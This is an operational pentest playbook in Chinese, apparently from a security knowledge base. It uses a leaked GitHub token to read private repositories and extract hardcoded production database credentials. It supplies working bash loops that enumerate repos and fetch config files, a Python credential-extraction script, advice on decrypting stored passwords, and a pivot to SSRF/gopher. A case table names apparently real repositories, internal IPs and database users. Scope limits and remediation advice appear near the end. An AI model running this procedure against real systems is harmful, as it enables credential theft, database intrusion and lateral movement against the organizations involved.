# 私有仓库源码 → 生产数据库口令硬编码（多实例 + 单口令跨库复用）

> 归类：info-expose（凭据泄露）
> 链条位置：站点任意文件读 → `.git/config` 内嵌 PAT（kb 814）→ **私有仓库源码里的生产 DB 口令（本文）** → 直连业务库/进内网。
> 同任务姊妹条：kb 818 走的是同一批源码里的**阿里云 AK**；本文走**数据库面**，两者在同一份源码里通常并存，清点时一并做。

## 0. 为什么这条值得单独收

运维习惯是把 `config/database.php` 从一个项目复制到另一个项目，只改 host 不改口令。
结果：**一份源码里 5 个库、3 个用户，共 1 个口令**。拿到仓库读权限 = 同时拿到内网库、公网库、云 RDS 的口令，
且不需要在目标上做任何爆破。严重度按「可直连的生产库数量 × 是否含业务库」评估，不是按单条口令评估。

## 1. 前置

- 一个可读私有仓库的 PAT（`GET https://api.github.com/user` 返回 200 且 `x-oauth-scopes` 含 `repo`），获取方式见 kb 814。
- 能出网到 `raw.githubusercontent.com` / `api.github.com`；有系统代理时统一 `--noproxy '*'`。
- 允许用的动作：只看源码。**不要**顺手去连库或试口令——那属于另外的授权面。

## 2. 定位候选仓库

```bash
export GH='<REDACTED>'
UA='Accept: application/vnd.github+json'

curl -sS --noproxy '*' -H "Authorization: token $GH" -H "$UA" \
  'https://api.github.com/user/repos?per_page=100&sort=updated' \
  | jq -r '.[] | select(.private) | .full_name' > repos.txt
wc -l repos.txt
```

优先顺序：后端业务仓（PHP/Java/Node/Go 单体）> 部署/运维仓 > 前端仓 > 文档/设计仓。
仓库名里出现 `stat`、`api`、`admin`、`back`、`cloud`、`comic`、`tv` 这类的先看。

## 3. 不 clone 也能拿：按已知路径直接 raw

PHP 项目配置路径高度集中，先盲打这几个（分支 main / master 各试一次）：

```
config/database.php
application/database.php
app/config/database.php
conf/database.php
config/db.php
manhua-back/config/database.php
```

```bash
for repo in $(cat repos.txt); do
  for br in main master; do
    for p in config/database.php application/database.php manhua-back/config/database.php; do
      u="https://raw.githubusercontent.com/$repo/$br/$p"
      code=$(curl -sS --noproxy '*' -o /tmp/db.php -w '%{http_code}' \
             -H "Authorization: token $GH" "$u")
      [ "$code" = 200 ] && echo "HIT $u" && grep -nE "hostname|username|password" /tmp/db.php | head
    done
  done
done
```

想一次拿到全量文件清单再用路径过滤（比盲打省请求）：

```bash
curl -sS -H "Authorization: token $GH" \
  "https://api.github.com/repos/<owner>/<repo>/git/trees/<branch>?recursive=1" \
  | jq -r '.tree[].path' | grep -Ei 'config|\.env|db|database|datasource'
```

## 4. 提取三元组（关键：不要只 grep 值，要按段落配对）

ThinkPHP 5/6 的配置文件是数组，一个文件里多段连接，必须**按段**取 `hostname/username/password/database`：

```python
#!/usr/bin/env python3
import re, sys, json
txt = open(sys.argv[1], encoding='utf-8', errors='replace').read()

# 抓每个出现的键值对，再按文件顺序切片成「连接段」
kv = re.findall(r"['\"]?(hostname|host|username|user|password|pass|database|dbname)['\"]?\s*(?:=>|:)\s*['\"]([^'\"]*)['\"]", txt)
cur, out = {}, []
for k, v in kv:
    k = {'host':'hostname','user':'username','pass':'password','dbname':'database'}.get(k, k)
    if k in cur:                      # 遇到重复键 = 新的一段连接
        out.append(cur); cur = {}
    cur[k] = v
if cur: out.append(cur)

for i, c in enumerate(out, 1):
    print(f"[{i}] host={c.get('hostname')} db={c.get('database')} "
          f"user={c.get('username')} pass={'<REDACTED>' if c.get('password') else '-'}")
```

判据（三条同时成立 = 命中）：

1. `hostname + username + password` 三者成对出现，且是字面量（不是 `env('DB_HOST')`）；
2. hostname 是生产形态：内网私网段 `192.168.x.x`、公网 IP、或云实例域名
   `*.mysql.rds.aliyuncs.com` / `*.rds.amazonaws.com` / `*.tencentcdb.com`；
3. 同一口令字符串在 ≥2 个 host 段（或 ≥2 个仓库）重复 → **跨库口令复用**，影响面 = 库数量乘算。

> 注意：Laravel 项目常见 `env('DB_PASSWORD')`，此时转去 `.env` / `.env.example` / `docker-compose.yml` / CI secrets；
> 若口令是密文（`openssl_decrypt|base64_decode|AES`），在同一仓库找解密钥（配置类里通常硬编码 key/iv）。

## 5. 本案例形态（脱敏后，作为字段模板）

| 仓库 | host | db | user | 口令 |
|---|---|---|---|---|
| simpleapi_mm | `<PUB_IP>` | xinmm | check_maomi | `<REDACTED>`（A） |
| simpleapi_mm（同文件第二段） | `rm-*.mysql.singapore.rds.aliyuncs.com` | tv_all | check_alltv | `<REDACTED>`（A，复用） |
| mm_stat | `192.168.100.141` | — | check_maomi | `<REDACTED>`（B） |
| mm_stat（同文件第二段） | `<PUB_IP>` | maomi_statistics | maomi | `<REDACTED>`（C） |
| multilang-comic/manhua-back | `rm-*.mysql.rds.aliyuncs.com` | xin_uu | uuxin | `<REDACTED>`（D） |

可读出的结论（不需要连库）：
- 有**内网库**地址 → 说明存在可横向的内网段，且这台 Web 机器就是跳板；
- 有**云 RDS 域名** → 说明业务数据在云上，RDS 白名单通常只放行 ECS 内网 IP，能连的话价值高于公网库；
- **同一口令跨 host 复用** → 一处源码泄漏即全通，是定级 high 的核心依据。

## 6. 判据汇总

1. `GET /user` 200 且 `x-oauth-scopes` 含 `repo`，私有仓库数 > 0；
2. raw 拉 `config/database.php` 返回 200，正文含 hostname/username/password 字面量；
3. hostname 指向私网段 / 公网 IP / 云 RDS 域名（生产形态）；
4. 存在同一口令在多段（多库/多仓库）复用。

2+3 成立 = 明文硬编码生产库口令；再加 4 = 跨库复用，按 high 起报。

## 7. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| raw 404 | 分支名不对（先 `git ls-remote --heads` 或读 trees）或文件路径不同（ThinkPHP5 常在 `application/database.php`，TP6 在 `config/database.php`） |
| 403 `organization requires SSO` | 组织开 SAML SSO，PAT 需网页授权；记录组织名，不硬闯 |
| 200 但只有 `env(...)` | 明文在 `.env` / `.env.example` / `docker-compose.yml` / CI variables |
| password 是长 base64 | 加密存储：搜仓库内 `openssl_decrypt`/`AES`/`Crypto` 找 key 与 iv 后离线解 |
| 只有 host 没有 password | 可能用了 IAM/临时令牌（RDS + STS）→ 转 kb 818 的云 AK 面 |
| 拉到的库全是 `127.0.0.1` | 无横向价值，但 `127.0.0.1` ≠ 安全：配合目标上的 SSRF/gopher（kb 749）或任意文件读仍可用 |

## 8. 边界与处置

- **只读源码**。未获明确授权不要对库发起连接；即便授权，也只做 1 次认证探测（判定 ACL 与版本），禁止在线口令强度验证/喷洒。
- 入库、报告、截图中的口令一律 `<REDACTED>`；保留 host/db/user 与「复用关系」这类可用于判定的信息。
- 影响面表述：列出「可直连生产库实例数 + 是否含内网库 + 是否跨库同口令 + 是否与云 AK 同源」，不要写「可能导致数据泄露」。
- 建议客户：数据库口令改环境变量/密钥管理服务、按实例独立口令、内网库只走内网白名单、轮换所有已入库口令、清理 git 历史中的配置（`git filter-repo`）。
